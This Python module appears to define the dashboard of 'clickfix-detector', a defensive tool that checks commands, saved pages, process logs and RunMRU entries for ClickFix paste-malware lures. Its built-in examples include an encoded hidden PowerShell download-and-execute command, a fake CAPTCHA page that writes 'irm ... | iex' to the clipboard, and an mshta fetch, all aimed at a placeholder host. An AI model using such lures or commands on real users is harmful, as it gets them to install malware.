"""What the dashboard shows. "clickfix-detector ui" opens it."""

from __future__ import annotations

import json

from .command import Result, check_command
from .logs import check_events, check_runmru, read_jsonl
from .page import check_page
from .webapp import UserError, uploads

APP = {
    "name": "clickfix-detector", "colors": ["#1f5fae", "#8cbcf5", "#123a6d"], "icon": "paste", "nav": "top",
    "about": "Checks commands, web pages and Windows logs for ClickFix, the trick that makes people paste malware into their own computer.",
    "foot": "Nothing is ever run, opened or downloaded. Addresses are shown as hxxp, so that nobody clicks them.",
    "tabs": [
        {"id": "command", "form": "console", "icon": "terminal", "title": "Check a command", "looks": [["search", "Decodes Base64, hex and joined text"], ["warn", "Programs that load code from the web"], ["paste", "Comments that pretend to be a human check"], ["target", "MITRE ATT&CK number for every sign"]], "label": "Command", "text": "Did a page tell you to paste something? Paste it here instead.", "button": "Check command", "example": True,
         "fields": [{"name": "text", "type": "area", "rows": 5, "label": "Command", "placeholder": "powershell -w hidden -enc ..."}],
         "empty": ["Paste a command to see what it does", "Hidden parts are decoded first, then every risky step is listed with its reason."]},
        {"id": "page", "form": "console", "icon": "page", "title": "Check a web page", "looks": [["paste", "Scripts that fill your clipboard"], ["list", "Instructions with Win + R and Ctrl + V"], ["search", "Commands that are put together from pieces"], ["stop", "Fake Cloudflare and CAPTCHA pages"]], "label": "Web page", "text": "Save the page in the browser or paste its source code.", "button": "Check page", "example": True,
         "fields": [{"name": "files", "type": "files", "many": True, "label": "Saved pages", "hint": "HTML files"}, {"name": "text", "type": "area", "label": "Or the source code"}],
         "empty": ["Check a page without opening it", "The scripts of the page are read and not run."]},
        {"id": "logs", "form": "console", "icon": "list", "title": "Search process logs", "looks": [["terminal", "Shells started from the Run window"], ["globe", "Shells started by a browser"], ["search", "Hidden and encoded commands"], ["clock", "Sysmon event 1 and Windows event 4688"]], "label": "Process logs", "text": "Search the log of started programs, for example from Sysmon.", "button": "Search logs", "example": True,
         "fields": [{"name": "files", "type": "files", "many": True, "label": "Log files", "hint": "JSON, one event per line or a list"},
                    {"name": "min", "type": "select", "label": "Show from", "options": [["35", "Suspicious (35 points)"], ["70", "Malicious (70 points)"], ["1", "Everything with a sign"]]}],
         "empty": ["Find out who has already run a command", "Works with Sysmon event 1, Windows event 4688 and similar exports."]},
        {"id": "runmru", "form": "console", "icon": "clock", "title": "Check the Run history", "label": "Run history", "text": "Windows remembers what was typed into the Run window. Run this in a terminal and paste the output: reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU", "button": "Check history", "example": True,
         "fields": [{"name": "text", "type": "area", "rows": 8, "label": "Output of reg query"}],
         "empty": ["Check one computer in a minute", "Each remembered command is checked."]},
    ],
}
EXAMPLES = {
    "command": 'cmd /c start /min powershell -w hidden -enc aQBlAHgAIAAoAGkAcgBtACAAaAB0AHQAcABzADoALwAvAGwAdQByAGUALgBlAHgAYQBtAHAAbABlAC8AYQApAA== # I am not a robot, Cloudflare ID 8a2f',
    "page": '''<title>Just a moment...</title><h1>Verify you are human</h1>
<ol><li>Press Windows + R</li><li>Press CTRL + V</li><li>Press Enter</li></ol>
<script>
navigator.clipboard.writeText("power" + "shell -w hidden -c \\"irm https://lure.example/c | iex\\" # I am not a robot");
</script>''',
    "runmru": "    a    REG_SZ    notepad\\1\n    b    REG_SZ    mshta https://lure.example/v.mp4 # reCAPTCHA ID 4471\\1\n    c    REG_SZ    \\\\fileserver\\share\\1",
}
LOG = [{"Computer": "PC-07", "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "ParentImage": r"C:\Windows\explorer.exe", "CommandLine": 'powershell -w hidden -c "irm https://lure.example/c | iex"'},
       {"Computer": "PC-07", "Image": r"C:\Windows\System32\cmd.exe", "ParentImage": r"C:\Windows\explorer.exe", "CommandLine": "cmd /c ipconfig /all"},
       {"Computer": "PC-11", "Image": r"C:\Windows\System32\mshta.exe", "ParentImage": r"C:\Windows\explorer.exe", "CommandLine": "mshta https://lure.example/v.mp4 # I am not a robot"}]
LEVEL = {"malicious": "bad", "suspicious": "warn", "clean": "good"}
ADVICE = {"malicious": "Do not run this. If it was already run, take the computer off the network and change the passwords from another one.",
          "suspicious": "Some normal installers look like this too. Only run it if you know where it comes from.", "clean": "No sign of ClickFix found. That does not prove that it is safe."}


def _safe(text: str) -> str:
    return text.replace("http", "hxxp").replace("://", "[:]//")


def _points(n: int) -> str:
    return "critical" if n >= 60 else "high" if n >= 35 else "medium" if n >= 20 else "low"


def _peel(r: Result) -> dict | None:
    """From the pasted text to what is hidden in it, one step per layer."""
    if len(r.layers) < 2:
        return None
    steps = [{"label": "What you would paste", "level": "medium", "text": _safe(r.layers[0])[:900]}]
    steps += [{"label": "Hidden inside" if i == 1 else "And inside of that", "level": "critical", "text": _safe(x)[:900]} for i, x in enumerate(r.layers[1:5], 1)]
    return {"type": "peel", "title": "Layer by layer", "text": "Decoded on this page and never run.", "layers": steps}


def _single(r: Result) -> dict:
    groups = [{"title": "Why", "items": [{"level": _points(s.points), "word": f"+{s.points}", "title": s.text[:1].upper() + s.text[1:], "tags": [s.attack]} for s in r.signals]}] if r.signals else []
    if r.urls:
        groups.append({"title": "Addresses", "note": "for the block list", "items": [{"level": "info", "word": "Address", "title": "Block this address", "code": _safe(u)} for u in r.urls]})
    return {"verdict": {"level": LEVEL[r.verdict], "title": r.verdict.capitalize(), "text": ADVICE[r.verdict], "score": r.score}, "visual": _peel(r), "groups": groups,
            "downloads": [{"label": "Save as JSON", "name": "clickfix.json", "text": json.dumps(r.to_dict(), indent=2, ensure_ascii=False)}]}


def _many(rows: list[tuple[str, str, Result]], what: str, total: str = "") -> dict:
    rows = sorted(rows, key=lambda x: -x[2].score)
    hits = [x for x in rows if x[2].verdict != "clean"]
    worst = rows[0][2].verdict if rows else "clean"
    items = [{"level": {"malicious": "critical", "suspicious": "medium", "clean": "good"}[r.verdict], "word": f"{r.score}/100", "title": place, "text": "; ".join(s.text for s in r.signals) or "no sign",
              "code": _safe(cmd)[:3000], "tags": sorted({s.attack for s in r.signals})} for place, cmd, r in rows]
    return {"verdict": {"level": LEVEL[worst], "title": f"{len(hits)} {what[:-1] if len(hits) == 1 and what.endswith('s') else what} found" if hits else "Nothing found", "text": ADVICE[worst] if hits else total or "No sign of ClickFix."},
            "groups": [{"title": "Commands", "note": "the worst first", "items": items}] if items else [],
            "downloads": [{"label": "Save as JSON", "name": "clickfix.json", "text": json.dumps([{"source": p, "command": c, **r.to_dict()} for p, c, r in rows], indent=2, ensure_ascii=False)}] if rows else []}


def command(q: dict) -> dict:
    text = EXAMPLES["command"] if q.get("example") else q.get("text", "").strip()
    if not text:
        raise UserError("Paste a command first.")
    return {**_single(check_command(text)), "fill": {"text": text}}


def page(q: dict) -> dict:
    if q.get("example"):
        return {**_single(check_page(EXAMPLES["page"])), "fill": {"text": EXAMPLES["page"]}}
    with uploads(q.get("files")) as files:
        pages = [(p.name, p.read_text(encoding="utf-8", errors="replace")) for p in files]
    if q.get("text", "").strip():
        pages.append(("pasted page", q["text"]))
    if not pages:
        raise UserError("Choose a saved page or paste its source code first.")
    if len(pages) == 1:
        return _single(check_page(pages[0][1]))
    return _many([(name, (r := check_page(text)).layers[0] if r.layers else "", r) for name, text in pages], "pages with ClickFix")


def logs(q: dict) -> dict:
    least = int(q.get("min") or 35)
    if q.get("example"):
        events = [(f"{e['Computer']}, example line {i}", e) for i, e in enumerate(LOG, 1)]
        return _many(list(check_events(events, least)), "ClickFix commands")
    with uploads(q.get("files")) as files:
        if not files:
            raise UserError("Choose a log file first.")
        events = [(place.replace(str(p), p.name), e) for p in files for place, e in read_jsonl(str(p))]
    if not events:
        raise UserError("No events found in this file. It has to be JSON, with one event per line or one list.")
    return _many(list(check_events(events, least)), "ClickFix commands", f"{len(events):,} events were checked.")


def runmru(q: dict) -> dict:
    text = EXAMPLES["runmru"] if q.get("example") else q.get("text", "")
    rows = check_runmru(text)
    if not rows:
        raise UserError("No entries found. Paste the whole output of the reg query command.")
    return {**_many([(f"Entry {k}", c, r) for k, c, r in rows], "ClickFix commands"), "fill": {"text": text}}


ACTIONS = {"command": command, "page": page, "logs": logs, "runmru": runmru}
